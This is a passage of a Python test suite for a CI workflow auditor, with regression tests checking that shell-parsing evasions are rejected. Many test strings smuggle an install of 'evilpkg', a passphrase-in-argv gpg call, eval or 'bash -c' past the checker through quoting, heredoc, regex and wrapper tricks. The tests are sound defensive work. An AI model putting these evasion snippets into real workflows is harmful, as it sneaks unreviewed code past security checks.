        repo_short = _make_valid_repo(tmp_path / "short_circuit_ok")
        wf_short = repo_short / ".github" / "workflows" / "release.yml"
        orig_short = wf_short.read_text(encoding="utf-8")
        mut_short = orig_short.replace(
            'if [ -z "$GPG_KEY" ]; then exit 1; fi',
            '[ -z "$GPG_KEY" ] && exit 1',
        ).replace(
            "if [ ! -s release-assets/SHA256SUMS.asc ]; then exit 1; fi",
            '[ "$IS_PRERELEASE" != "true" ] && [ ! -s release-assets/SHA256SUMS.asc ] && exit 1',
        )
        assert mut_short != orig_short
        wf_short.write_text(mut_short, encoding="utf-8")
        assert _drift_mod.check_workflows(repo_root=repo_short) == []


class TestRound6RemediationR5C01ThroughR5C08:
    """Regression gates for R5C-01 through R5C-08 remediation findings."""

    def test_r5c01_single_quote_in_double_quoted_param_expansion_rejected(self) -> None:
        """R5C-01: Single-quote inside double-quoted ${...} cannot swallow commands."""
        attack_vectors = (
            (
                'echo "${X:-\'}" ; pip install evilpkg ; : "\'}"',
                "--require-hashes",
            ),
            (
                'echo "${X:-\'}" ; gpg --passphrase "$S" -b a ; : "\'}"',
                "prohibited gpg --passphrase in argv",
            ),
            (
                'echo "${X:-\'}" ; go test ./... || true ; : "\'}"',
                "prohibited '|| true'",
            ),
            (
                'echo "${X:-\'$(pip install evilpkg)\'}"',
                "--require-hashes",
            ),
            (
                'echo "${X:-\'}" # \'}" ; pip install evilpkg',
                "--require-hashes",
            ),
        )
        for script, expected_substr in attack_vectors:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", script)
            assert any(expected_substr in e for e in errs), (
                f"expected {expected_substr!r} for {script!r}, got {errs!r}"
            )

        benign_vectors = (
            'echo "${X:-\'}"',
            'echo "${X:-\'a\'}"',
        )
        for script in benign_vectors:
            assert _drift_mod._audit_run_script("ci.yml", "test", "Step", script) == []

    def test_r5c02_heredoc_tab_stripping_before_nested_expansion_rejected(self) -> None:
        """R5C-02: <<- heredoc strips leading tabs before nested command expansion."""
        script_pip = (
            "cat <<-OUTER\n"
            "\t$(\n"
            "\tcat <<'INNER' >/dev/null\n"
            "\tINNER\n"
            "\tpip install evilpkg\n"
            "\techo \\\n"
            "INNER\n"
            "\t)\n"
            "\tOUTER\n"
        )
        errs_pip = _drift_mod._audit_run_script("ci.yml", "test", "Step", script_pip)
        assert any("--require-hashes" in e for e in errs_pip), (
            f"expected --require-hashes for pip heredoc attack, got {errs_pip!r}"
        )

        script_gpg = (
            "cat <<-OUTER\n"
            "\t$(\n"
            "\tcat <<'INNER' >/dev/null\n"
            "\tINNER\n"
            '\tgpg --passphrase "$S" -b a\n'
            "\techo \\\n"
            "INNER\n"
            "\t)\n"
            "\tOUTER\n"
        )
        errs_gpg = _drift_mod._audit_run_script("ci.yml", "test", "Step", script_gpg)
        assert any("prohibited gpg --passphrase in argv" in e for e in errs_gpg), (
            f"expected gpg error for heredoc attack, got {errs_gpg!r}"
        )

    def test_r5c03_double_bracket_regex_grouping_rparen_close_rejected(self) -> None:
        """R5C-03: [[ ... =~ ... ]] terminates regex before grouping ')' so ']]' closes cleanly."""
        attack_vectors = (
            ("[[ (a =~ a)]] ; pip install evilpkg ; : ]]", "--require-hashes"),
            (
                '[[ (a =~ (a))]] ; gpg --passphrase "$S" -b a ; : ]]',
                "prohibited gpg --passphrase in argv",
            ),
            ("[[ ((a =~ a))]] ; pip install evilpkg ; : ]]", "--require-hashes"),
            ("[[ (a =~ [a)]] ; pip install evilpkg ; : ]]", "--require-hashes"),
        )
        for script, expected_substr in attack_vectors:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", script)
            assert any(expected_substr in e for e in errs), (
                f"expected {expected_substr!r} for {script!r}, got {errs!r}"
            )

        benign_vectors = (
            "[[ a =~ [[:digit:]] ]]",
            "[[ a =~ (foo) ]]",
            "[[ a =~ [)] ]]",
            (
                'if [[ ! "$FULL_REF" =~ ^refs/tags/v[0-9]+\\.[0-9]+\\.[0-9]+(-rc[0-9]+)?$ ]]; '
                "then exit 1; fi"
            ),
        )
        for script in benign_vectors:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", script)
            assert errs == [], f"expected clean for benign {script!r}, got {errs!r}"

    def test_r5c04_time_double_dash_and_external_time_wrapper_rejected(self) -> None:
        """R5C-04: Bash time -- / time -p -- and external time wrappers are unwrapped."""
        attack_vectors = (
            ("time -- pip install evilpkg", "--require-hashes"),
            (
                'time -p -- gpg --passphrase "$S" -b a',
                "prohibited gpg --passphrase in argv",
            ),
            ("time -- python3 -m build analyzer", "--no-isolation"),
            ("go test ./... || time -- true", "prohibited '|| true'"),
            ("/usr/bin/time -o /dev/null pip install evilpkg", "--require-hashes"),
            ("env time python3 -m build analyzer", "--no-isolation"),
            ("\\time pip install evilpkg", "--require-hashes"),
        )
        for script, expected_substr in attack_vectors:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", script)
            assert any(expected_substr in e for e in errs), (
                f"expected {expected_substr!r} for {script!r}, got {errs!r}"
            )

        benign_vectors = (
            "time -- echo ok",
            "/usr/bin/time -o /dev/null echo ok",
        )
        for script in benign_vectors:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", script)
            assert errs == [], f"expected clean for benign {script!r}, got {errs!r}"

    def test_r5c05_line_continued_named_fd_redirection_rejected(self) -> None:
        """R5C-05: Line-continued named-FD redirections cannot hide command argv[0]."""
        attack_vectors = (
            ("{f\\\nd}>/dev/null pip install evilpkg", "--require-hashes"),
            (
                '{\\\nfd}>/dev/null gpg --passphrase "$S" -b a',
                "prohibited gpg --passphrase in argv",
            ),
            ("go test ./... || {f\\\nd}>/dev/null true", "prohibited '|| true'"),
        )
        for script, expected_substr in attack_vectors:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", script)
            assert any(expected_substr in e for e in errs), (
                f"expected {expected_substr!r} for {script!r}, got {errs!r}"
            )

        benign_script = "{f\\\nd}>/dev/null echo ok"
        errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", benign_script)
        assert errs == [], f"expected clean for benign {benign_script!r}, got {errs!r}"

    def test_r5c06_scoped_exit_guard_rejects_unreachable_and_non_terminating_guards(
        self, tmp_path: pathlib.Path
    ) -> None:
        """R5C-06: Scoped exit guard rejects unreachable and non-terminating guards."""
        repo_gpg = _make_valid_repo(tmp_path / "gpg_echo_wrap")
        wf_gpg = repo_gpg / ".github" / "workflows" / "release.yml"
        orig_gpg = wf_gpg.read_text(encoding="utf-8")
        mut_gpg = orig_gpg.replace(
            'if [ -z "$GPG_KEY" ]; then exit 1; fi',
            'echo "$(if [ -z "$GPG_KEY" ]; then exit 1; fi)"',
        )
        assert mut_gpg != orig_gpg
        wf_gpg.write_text(mut_gpg, encoding="utf-8")
        gpg_errors = _drift_mod.check_workflows(repo_root=repo_gpg)
        assert any("RELEASE_GPG_PRIVATE_KEY" in e for e in gpg_errors), gpg_errors

        repo_asc = _make_valid_repo(tmp_path / "asc_unused_func")
        wf_asc = repo_asc / ".github" / "workflows" / "release.yml"
        orig_asc = wf_asc.read_text(encoding="utf-8")
        mut_asc = orig_asc.replace(
            "if [ ! -s release-assets/SHA256SUMS.asc ]; then exit 1; fi",
            "unused() { if [ ! -s release-assets/SHA256SUMS.asc ]; then exit 1; fi; }",
        )
        assert mut_asc != orig_asc
        wf_asc.write_text(mut_asc, encoding="utf-8")
        asc_errors = _drift_mod.check_workflows(repo_root=repo_asc)
        assert any("SHA256SUMS.asc" in e for e in asc_errors), asc_errors

        repo_cond = _make_valid_repo(tmp_path / "cond_false_and")
        wf_cond = repo_cond / ".github" / "workflows" / "release.yml"
        orig_cond = wf_cond.read_text(encoding="utf-8")
        mut_cond = orig_cond.replace(
            "if [ ! -s release-assets/SHA256SUMS.asc ]; then exit 1; fi",
            "false && { [ ! -s release-assets/SHA256SUMS.asc ] && exit 1; }",
        )
        assert mut_cond != orig_cond
        wf_cond.write_text(mut_cond, encoding="utf-8")
        cond_errors = _drift_mod.check_workflows(repo_root=repo_cond)
        assert any("SHA256SUMS.asc" in e for e in cond_errors), cond_errors

        repo_elif = _make_valid_repo(tmp_path / "elif_guard")
        wf_elif = repo_elif / ".github" / "workflows" / "release.yml"
        orig_elif = wf_elif.read_text(encoding="utf-8")
        mut_elif = orig_elif.replace(
            'if [ -z "$GPG_KEY" ]; then exit 1; fi',
            'if true; then echo x; elif [ -z "$GPG_KEY" ]; then exit 1; fi',
        )
        assert mut_elif != orig_elif
        wf_elif.write_text(mut_elif, encoding="utf-8")
        elif_errors = _drift_mod.check_workflows(repo_root=repo_elif)
        assert any("RELEASE_GPG_PRIVATE_KEY" in e for e in elif_errors), elif_errors

        repo_exit0 = _make_valid_repo(tmp_path / "exit0_guard")
        wf_exit0 = repo_exit0 / ".github" / "workflows" / "release.yml"
        orig_exit0 = wf_exit0.read_text(encoding="utf-8")
        mut_exit0 = orig_exit0.replace(
            'if [ -z "$GPG_KEY" ]; then exit 1; fi',
            'if [ -z "$GPG_KEY" ]; then exit 0; exit 1; fi',
        )
        assert mut_exit0 != orig_exit0
        wf_exit0.write_text(mut_exit0, encoding="utf-8")
        exit0_errors = _drift_mod.check_workflows(repo_root=repo_exit0)
        assert any("RELEASE_GPG_PRIVATE_KEY" in e for e in exit0_errors), exit0_errors

        assert _drift_mod.check_workflows() == []

    def test_r5c07_or_fallback_closed_positive_allowlist(self) -> None:
        """R5C-07: Closed positive allowlist on non-conditional || fallbacks."""
        attack_vectors = (
            "go test ./... || exit -- 0",
            'go test ./... || exit " 0"',
            "go test ./... || exit 256",
            "go test ./... || X=1",
            "go test ./... || (( 1 ))",
            "go test ./... || [[ 1 ]]",
            "go test ./... || ! (exit 1)",
            "go test ./... || echo ok",
            "go test ./... || { echo fail; exit; }",
            "go test ./... || { exit 1; } | true",
            "go test ./... || { exit 0; exit 1; }",
            "go test ./... || { false; (( 1 )); }",
        )
        for script in attack_vectors:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", script)
            assert errs != [], f"expected rejection for {script!r}, got {errs!r}"

        benign_vectors = (
            "go test ./... || exit 1",
            "go test ./... || exit",
            "go test ./... || false",
            "go test ./... || { echo fail >&2; exit 1; }",
            "go test ./... || ( echo fail >&2; exit 1 )",
        )
        for script in benign_vectors:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", script)
            assert errs == [], f"expected clean for benign {script!r}, got {errs!r}"

    def test_r5c08_workflow_shell_allowlist_and_windows_runs_on_fail_closed(
        self, tmp_path: pathlib.Path
    ) -> None:
        """R5C-08: Closed shell allowlist and fail-closed omitted shell on Windows/matrix."""
        repo_a = _make_valid_repo(tmp_path / "shell_pip")
        wf_a = repo_a / ".github" / "workflows" / "ci.yml"
        wf_a.write_text(
            textwrap.dedent(
                """\
                name: CI
                on: push
                permissions: {}
                jobs:
                  test:
                    runs-on: ubuntu-latest
                    steps:
                      - name: Test
                        shell: "pip install evilpkg && bash {0}"
                        run: echo ok
                """
            ),
            encoding="utf-8",
        )
        errs_a = _drift_mod.check_workflows(repo_root=repo_a)
        assert any("unsupported shell" in e for e in errs_a), (
            f"expected unsupported shell, got {errs_a!r}"
        )

        repo_b = _make_valid_repo(tmp_path / "shell_pwsh")
        wf_b = repo_b / ".github" / "workflows" / "ci.yml"
        wf_b.write_text(
            textwrap.dedent(
                """\
                name: CI
                on: push
                permissions: {}
                jobs:
                  test:
                    runs-on: ubuntu-latest
                    steps:
                      - name: Test
                        shell: pwsh
                        run: Start-Process -Wait pip -ArgumentList install,evilpkg
                """
            ),
            encoding="utf-8",
        )
        errs_b = _drift_mod.check_workflows(repo_root=repo_b)
        assert any("unsupported shell" in e for e in errs_b), (
            f"expected unsupported shell, got {errs_b!r}"
        )

        repo_c = _make_valid_repo(tmp_path / "shell_cmd")
        wf_c = repo_c / ".github" / "workflows" / "ci.yml"
        wf_c.write_text(
            textwrap.dedent(
                """\
                name: CI
                on: push
                permissions: {}
                jobs:
                  test:
                    runs-on: ubuntu-latest
                    steps:
                      - name: Test
                        shell: cmd
                        run: call pip install evilpkg
                """
            ),
            encoding="utf-8",
        )
        errs_c = _drift_mod.check_workflows(repo_root=repo_c)
        assert any("unsupported shell" in e for e in errs_c), (
            f"expected unsupported shell, got {errs_c!r}"
        )

        repo_d = _make_valid_repo(tmp_path / "defaults_pwsh")
        wf_d = repo_d / ".github" / "workflows" / "ci.yml"
        wf_d.write_text(
            textwrap.dedent(
                """\
                name: CI
                on: push
                permissions: {}
                defaults:
                  run:
                    shell: pwsh
                jobs:
                  test:
                    runs-on: ubuntu-latest
                    defaults:
                      run:
                        shell: pwsh
                    steps:
                      - name: Test
                        run: echo ok
                """
            ),
            encoding="utf-8",
        )
        errs_d = _drift_mod.check_workflows(repo_root=repo_d)
        default_shell_errs = [e for e in errs_d if "unsupported defaults.run.shell" in e]
        assert len(default_shell_errs) == 2, f"expected wf + job defaults errors, got {errs_d!r}"

        repo_e = _make_valid_repo(tmp_path / "windows_omitted")
        wf_e = repo_e / ".github" / "workflows" / "ci.yml"
        wf_e.write_text(
            textwrap.dedent(
                """\
                name: CI
                on: push
                permissions: {}
                jobs:
                  test_win:
                    runs-on: windows-latest
                    steps:
                      - name: Test
                        run: echo ok
                  test_matrix:
                    runs-on: "${{ matrix.os }}"
                    strategy:
                      matrix:
                        os: [windows-2022]
                    steps:
                      - name: Test
                        run: echo ok
                  test_dict:
                    runs-on: {labels: [windows-2022]}
                    steps:
                      - name: Test
                        run: echo ok
                """
            ),
            encoding="utf-8",
        )
        errs_e = _drift_mod.check_workflows(repo_root=repo_e)
        for job_name in ("test_win", "test_matrix", "test_dict"):
            assert any(job_name in e and "explicit shell" in e for e in errs_e), (
                f"expected explicit shell error for {job_name}, got {errs_e!r}"
            )

        repo_ubuntu = _make_valid_repo(tmp_path / "ubuntu_omitted")
        wf_ubuntu = repo_ubuntu / ".github" / "workflows" / "shell-probe.yml"
        wf_ubuntu.write_text(
            textwrap.dedent(
                """\
                name: ShellProbe
                on: push
                permissions: {}
                jobs:
                  test:
                    runs-on: ubuntu-latest
                    timeout-minutes: 15
                    steps:
                      - name: Test
                        run: echo ok
                """
            ),
            encoding="utf-8",
        )
        assert _drift_mod.check_workflows(repo_root=repo_ubuntu) == []

        repo_win_sh = _make_valid_repo(tmp_path / "win_explicit_sh")
        wf_win_sh = repo_win_sh / ".github" / "workflows" / "shell-probe.yml"
        wf_win_sh.write_text(
            textwrap.dedent(
                """\
                name: ShellProbe
                on: push
                permissions: {}
                jobs:
                  test:
                    runs-on: windows-latest
                    timeout-minutes: 15
                    steps:
                      - name: Test
                        shell: sh
                        run: echo ok
                """
            ),
            encoding="utf-8",
        )
        errs_win_sh = _drift_mod.check_workflows(repo_root=repo_win_sh)
        assert any("unsupported shell" in e for e in errs_win_sh), (
            f"expected unsupported shell for 'sh', got {errs_win_sh!r}"
        )

        repo_win_bash = _make_valid_repo(tmp_path / "win_explicit_bash")
        wf_win_bash = repo_win_bash / ".github" / "workflows" / "shell-probe.yml"
        wf_win_bash.write_text(
            textwrap.dedent(
                """\
                name: ShellProbe
                on: push
                permissions: {}
                jobs:
                  test:
                    runs-on: windows-latest
                    timeout-minutes: 15
                    steps:
                      - name: Test
                        shell: bash
                        run: echo ok
                """
            ),
            encoding="utf-8",
        )
        assert _drift_mod.check_workflows(repo_root=repo_win_bash) == []
        assert _drift_mod.check_workflows() == []


class TestOptionAHardeningR6C01ThroughR6C07:
    """Tests for Option A hardening items R6C01 through R6C07."""

    def test_option_a_bash_only_shell_allowlist(self, tmp_path: pathlib.Path) -> None:
        """Assert ALLOWED_WORKFLOW_SHELLS and verify shell rejection/passing."""
        allowed_shells = _drift_mod.ALLOWED_WORKFLOW_SHELLS
        assert allowed_shells == frozenset({"bash"})

        # Step-level shell: sh should be REJECTED
        repo_sh = _make_valid_repo(tmp_path / "step_sh")
        wf_sh = repo_sh / ".github" / "workflows" / "shell-probe.yml"
        wf_sh.write_text(
            textwrap.dedent(
                """\
                name: ShellProbe
                on: push
                permissions: {}
                jobs:
                  test:
                    runs-on: ubuntu-latest
                    timeout-minutes: 15
                    steps:
                      - name: Test
                        shell: sh
                        run: echo ok
                """
            ),
            encoding="utf-8",
        )
        errs_sh = _drift_mod.check_workflows(repo_root=repo_sh)
        assert any("unsupported shell" in e for e in errs_sh), (
            f"expected unsupported shell for step shell: sh, got {errs_sh!r}"
        )

        # Workflow defaults.run.shell: sh should be REJECTED
        repo_wf_sh = _make_valid_repo(tmp_path / "wf_sh")
        wf_wf_sh = repo_wf_sh / ".github" / "workflows" / "shell-probe.yml"
        wf_wf_sh.write_text(
            textwrap.dedent(
                """\
                name: ShellProbe
                on: push
                permissions: {}
                defaults:
                  run:
                    shell: sh
                jobs:
                  test:
                    runs-on: ubuntu-latest
                    timeout-minutes: 15
                    steps:
                      - name: Test
                        run: echo ok
                """
            ),
            encoding="utf-8",
        )
        errs_wf_sh = _drift_mod.check_workflows(repo_root=repo_wf_sh)
        assert any("unsupported defaults.run.shell" in e for e in errs_wf_sh), (
            f"expected unsupported defaults.run.shell, got {errs_wf_sh!r}"
        )

        # Job defaults.run.shell: sh should be REJECTED
        repo_job_sh = _make_valid_repo(tmp_path / "job_sh")
        wf_job_sh = repo_job_sh / ".github" / "workflows" / "shell-probe.yml"
        wf_job_sh.write_text(
            textwrap.dedent(
                """\
                name: ShellProbe
                on: push
                permissions: {}
                jobs:
                  test:
                    runs-on: ubuntu-latest
                    timeout-minutes: 15
                    defaults:
                      run:
                        shell: sh
                    steps:
                      - name: Test
                        run: echo ok
                """
            ),
            encoding="utf-8",
        )
        errs_job_sh = _drift_mod.check_workflows(repo_root=repo_job_sh)
        assert any("unsupported defaults.run.shell" in e for e in errs_job_sh), (
            f"expected unsupported defaults.run.shell in job, got {errs_job_sh!r}"
        )

        # Step-level shell: bash should PASS
        repo_step_bash = _make_valid_repo(tmp_path / "step_bash")
        wf_step_bash = repo_step_bash / ".github" / "workflows" / "shell-probe.yml"
        wf_step_bash.write_text(
            textwrap.dedent(
                """\
                name: ShellProbe
                on: push
                permissions: {}
                jobs:
                  test:
                    runs-on: ubuntu-latest
                    timeout-minutes: 15
                    steps:
                      - name: Test
                        shell: bash
                        run: echo ok
                """
            ),
            encoding="utf-8",
        )
        assert _drift_mod.check_workflows(repo_root=repo_step_bash) == []

        # defaults.run.shell: bash should PASS
        repo_wf_bash = _make_valid_repo(tmp_path / "wf_bash")
        wf_wf_bash = repo_wf_bash / ".github" / "workflows" / "shell-probe.yml"
        wf_wf_bash.write_text(
            textwrap.dedent(
                """\
                name: ShellProbe
                on: push
                permissions: {}
                defaults:
                  run:
                    shell: bash
                jobs:
                  test:
                    runs-on: ubuntu-latest
                    timeout-minutes: 15
                    steps:
                      - name: Test
                        run: echo ok
                """
            ),
            encoding="utf-8",
        )
        assert _drift_mod.check_workflows(repo_root=repo_wf_bash) == []

    def test_option_a_runs_on_closed_positive_allowlist(self, tmp_path: pathlib.Path) -> None:
        """Verify omitted shell: rejection for non-POSIX runs-on and passing for POSIX."""
        # Cases that should be REJECTED with 'explicit shell'
        rejected_runs_on = [
            "self-hosted",
            "[self-hosted, Linux]",
            "[self-hosted, win64]",
            "[ubuntu-latest, self-hosted]",
            "[ubuntu-latest]",
            "{group: default}",
            "{labels: [ubuntu-latest]}",
            "windows-latest",
            '"${{ matrix.os }}"',
            "custom-linux-runner",
            '"ubuntu-latest "',
        ]
        for idx, runs_on_val in enumerate(rejected_runs_on):
            repo = _make_valid_repo(tmp_path / f"reject_{idx}")
            wf = repo / ".github" / "workflows" / "shell-probe.yml"
            wf.write_text(
                textwrap.dedent(
                    f"""\
                    name: ShellProbe
                    on: push
                    permissions: {{}}
                    jobs:
                      test:
                        runs-on: {runs_on_val}
                        timeout-minutes: 15
                        steps:
                          - name: Test
                            run: echo ok
                    """
                ),
                encoding="utf-8",
            )
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("explicit shell" in e for e in errs), (
                f"expected 'explicit shell' error for runs-on={runs_on_val!r}, got {errs!r}"
            )

        # Cases that should PASS cleanly (single GitHub-hosted POSIX strings)
        passed_runs_on = [
            "ubuntu-latest",
            "ubuntu-24.04-arm",
            "macos-14",
            "macos-15",
            "macOS-14-large",
        ]
        for idx, runs_on_val in enumerate(passed_runs_on):
            repo = _make_valid_repo(tmp_path / f"pass_{idx}")
            wf = repo / ".github" / "workflows" / "shell-probe.yml"
            wf.write_text(
                textwrap.dedent(
                    f"""\
                    name: ShellProbe
                    on: push
                    permissions: {{}}
                    jobs:
                      test:
                        runs-on: {runs_on_val}
                        timeout-minutes: 15
                        steps:
                          - name: Test
                            run: echo ok
                    """
                ),
                encoding="utf-8",
            )
            errs_pass = _drift_mod.check_workflows(repo_root=repo)
            assert errs_pass == [], (
                f"unexpected errors for runs-on={runs_on_val!r}: {errs_pass!r}"
            )

        # 'self-hosted', '[self-hosted, Linux]', and '{group: default}' should PASS
        # when explicit shell: bash is provided
        explicit_targets = ("self-hosted", "[self-hosted, Linux]", "{group: default}")
        for idx, runs_on_val in enumerate(explicit_targets):
            repo = _make_valid_repo(tmp_path / f"explicit_{idx}")
            wf = repo / ".github" / "workflows" / "shell-probe.yml"
            wf.write_text(
                textwrap.dedent(
                    f"""\
                    name: ShellProbe
                    on: push
                    permissions: {{}}
                    jobs:
                      test:
                        runs-on: {runs_on_val}
                        timeout-minutes: 15
                        steps:
                          - name: Test
                            shell: bash
                            run: echo ok
                    """
                ),
                encoding="utf-8",
            )
            assert _drift_mod.check_workflows(repo_root=repo) == [], (
                f"unexpected errors for runs-on={runs_on_val!r} with explicit shell: bash"
            )

        # Test explicit shell: bash on defaults.run.shell
        repo_defaults = _make_valid_repo(tmp_path / "pass_defaults")
        wf_defaults = repo_defaults / ".github" / "workflows" / "shell-probe.yml"
        wf_defaults.write_text(
            textwrap.dedent(
                """\
                name: ShellProbe
                on: push
                permissions: {}
                defaults:
                  run:
                    shell: bash
                jobs:
                  test:
                    runs-on: self-hosted
                    timeout-minutes: 15
                    steps:
                      - name: Test
                        run: echo ok
                """
            ),
            encoding="utf-8",
        )
        assert _drift_mod.check_workflows(repo_root=repo_defaults) == []

    def test_option_a_dynamic_shell_eval_source_dash_c_and_trap_or_fallback(
        self, tmp_path: pathlib.Path
    ) -> None:
        """Verify _audit_run_script rejects dynamic shell/eval/source and trap in fallbacks."""
        # Commands that should be REJECTED
        rejected_cmds = [
            ('eval "pip install evilpkg"', "prohibited dynamic shell execution 'eval'"),
            ('builtin eval "echo hi"', "prohibited dynamic shell execution 'eval'"),
            ('command eval "true"', "prohibited dynamic shell execution 'eval'"),
            ("source ./evil.sh", "prohibited dynamic shell sourcing"),
            (". ./evil.sh", "prohibited dynamic shell sourcing"),
            ("builtin source ./evil.sh", "prohibited dynamic shell sourcing"),
            ("builtin . ./evil.sh", "prohibited dynamic shell sourcing"),
            ('bash -c "pip install evilpkg"', "prohibited dynamic shell invocation"),
            ('sh -c "true"', "prohibited dynamic shell invocation"),
            ('dash -c "true"', "prohibited dynamic shell invocation"),
            ('zsh -c "true"', "prohibited dynamic shell invocation"),
            ('/bin/bash -ec "true"', "prohibited dynamic shell invocation"),
            ('bash -xc "true"', "prohibited dynamic shell invocation"),
            ('bash -ceu "true"', "prohibited dynamic shell invocation"),
            ('bash -o pipefail -c "true"', "prohibited dynamic shell invocation"),
            ('bash -oc pipefail "true"', "prohibited dynamic shell invocation"),
            ('bash +e -c "true"', "prohibited dynamic shell invocation"),
            ('bash +c "true"', "prohibited dynamic shell invocation"),
            ('bash --norc --noprofile -c "true"', "prohibited dynamic shell invocation"),
            ('bash --rcfile /dev/null -c "true"', "prohibited dynamic shell invocation"),
            ('env bash -c "true"', "prohibited dynamic shell invocation"),
        ]
        for cmd, expected_substr in rejected_cmds:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", cmd)
            assert any(expected_substr in e for e in errs), (
                f"expected '{expected_substr}' for cmd {cmd!r}, got {errs!r}"
            )

        # Commands that should be ACCEPTED (benign)
        accepted_cmds = [
            "bash scripts/run-pqcmap-lab.sh",
            "bash -e scripts/foo.sh -c arg",
            "bash -- -c",
            "./scripts/foo.sh",
            "git add .",
            "command -v bash",
            """trap 'rm -rf "$GPG_WORK"' EXIT""",
        ]
        for cmd in accepted_cmds:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", cmd)
            assert errs == [], f"unexpected errors for accepted cmd {cmd!r}: {errs!r}"

        # Non-terminal trap/eval/source/. inside non-conditional || compound fallbacks
        rejected_fallbacks = [
            (
                "go test ./... || { trap 'exit 0' EXIT; exit 1; }",
                "prohibited 'trap' in '||' fallback",
            ),
            (
                "go test ./... || ( trap 'exit 0' EXIT; exit 1 )",
                "prohibited 'trap' in '||' fallback",
            ),
            (
                "go test ./... || { builtin trap 'exit 0' EXIT; exit 1; }",
                "prohibited 'trap' in '||' fallback",
            ),
            (
                "go test ./... || { eval 'exit 0'; exit 1; }",
                "prohibited 'eval' in '||' fallback",
            ),
            (
                "go test ./... || { source ./x.sh; exit 1; }",
                "prohibited 'source' in '||' fallback",
            ),
            (
                "go test ./... || { . ./x.sh; exit 1; }",
                "prohibited '.' in '||' fallback",
            ),
        ]
        for cmd, expected_substr in rejected_fallbacks:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", cmd)
            assert any(expected_substr in e for e in errs), (
                f"expected '{expected_substr}' for cmd {cmd!r}, got {errs!r}"
            )

        # Release.yml guard mutation inserting trap before exit 1 should be rejected
        repo_guard = _make_valid_repo(tmp_path / "guard_mutation")
        wf_guard = repo_guard / ".github" / "workflows" / "release.yml"
        orig_content = wf_guard.read_text(encoding="utf-8")
        mutated_content = orig_content.replace(
            'if [ -z "$GPG_KEY" ]; then exit 1; fi',
            "if [ -z \"$GPG_KEY\" ]; then trap 'exit 0' EXIT; exit 1; fi",
        )
        assert mutated_content != orig_content
        wf_guard.write_text(mutated_content, encoding="utf-8")
        errs_guard = _drift_mod.check_workflows(repo_root=repo_guard)
        assert any("RELEASE_GPG_PRIVATE_KEY" in e for e in errs_guard), (
            f"expected RELEASE_GPG_PRIVATE_KEY error for guard mutation, got {errs_guard!r}"
        )

    def test_option_a_linux_execution_wrappers_unwrapped(self) -> None:
        """Verify setsid, ionice, taskset, chrt, and unshare wrappers are unwrapped."""
        rejected_wrappers = [
            ("setsid -w pip install evilpkg", "--require-hashes"),
            ("setsid --wait --fork -- python3 -m build analyzer", "--no-isolation"),
            ("go test ./... || setsid -f true", "prohibited '|| true'"),
            ("ionice -c 2 -n 0 pip install evilpkg", "--require-hashes"),
            (
                'ionice -c2 -n0 -t gpg --passphrase "$S" -b a',
                "prohibited gpg --passphrase in argv",
            ),
            ("ionice --class=2 --classdata=0 python3 -m build analyzer", "--no-isolation"),
            ("go test ./... || ionice -t true", "prohibited '|| true'"),
            ("taskset 0x1 pip install evilpkg", "--require-hashes"),
            ("taskset -c 0 python3 -m build analyzer", "--no-isolation"),
            (
                'taskset --cpu-list 0,1 gpg --passphrase "$S" -b a',
                "prohibited gpg --passphrase in argv",
            ),
            ('taskset -ac -- 0 bash -c "true"', "prohibited dynamic shell invocation"),
            ("go test ./... || taskset -c 0 true", "prohibited '|| true'"),
            ("chrt -o 0 pip install evilpkg", "--require-hashes"),
            ("chrt -o pip install evilpkg", "--require-hashes"),
            ("chrt -f 10 python3 -m build analyzer", "--no-isolation"),
            ('chrt -r 50 gpg --passphrase "$S" -b a', "prohibited gpg --passphrase in argv"),
            ('chrt -b 0 bash -ec "true"', "prohibited dynamic shell invocation"),
            (
                "chrt -d -T 10000 -P 20000 -D 20000 0 pip install evilpkg",
                "--require-hashes",
            ),
            ("go test ./... || chrt -i true", "prohibited '|| true'"),
            ("unshare -r pip install evilpkg", "--require-hashes"),
            ("unshare -U -r -w /tmp python3 -m build analyzer", "--no-isolation"),
            (
                'unshare --user --map-root-user --mount-proc -- gpg --passphrase "$S" -b a',
                "prohibited gpg --passphrase in argv",
            ),
            ("go test ./... || unshare -Ur true", "prohibited '|| true'"),
            (
                "setsid -w ionice -c 2 taskset -c 0 chrt -o 0 unshare -r pip install evilpkg",
                "--require-hashes",
            ),
        ]
        for cmd, expected_substr in rejected_wrappers:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", cmd)
            assert any(expected_substr in e for e in errs), (
                f"expected '{expected_substr}' for cmd {cmd!r}, got {errs!r}"
            )

        accepted_wrappers = [
            "setsid -w echo ok",
            "ionice -c 2 -n 0 echo ok",
            "ionice -p 1234",
            "taskset -c 0 echo ok",
            "taskset -p 1234",
            "chrt -o 0 echo ok",
            "chrt -o echo ok",
            "chrt -p 1234",
            "unshare -r echo ok",
        ]
        for cmd in accepted_wrappers:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", cmd)
            assert errs == [], f"unexpected errors for accepted wrapper cmd {cmd!r}: {errs!r}"

    def test_option_a_bare_time_gnu_options_fallback(self) -> None:
        """Verify bare time with GNU options falls back to wrapper unwrapping."""
        rejected_time = [
            ("time -o /dev/null pip install evilpkg", "--require-hashes"),
            ("time -p -o /dev/null pip install evilpkg", "--require-hashes"),
            ("time -v python3 -m build analyzer", "--no-isolation"),
            ('time -f "%e" gpg --passphrase "$S" -b a', "prohibited gpg --passphrase in argv"),
            ("time --output=/dev/null pip install evilpkg", "--require-hashes"),
            ('time --format="%e" python3 -m build analyzer', "--no-isolation"),
            ("time -po /dev/null pip install evilpkg", "--require-hashes"),
            ("go test ./... || time -o /dev/null true", "prohibited '|| true'"),
            ("go test ./... || time -p -o /dev/null true", "prohibited '|| true'"),
            ("go test ./... || ! time -o /dev/null false", "prohibited '|| ! false'"),
            ('time -o /dev/null bash -c "true"', "prohibited dynamic shell invocation"),
        ]
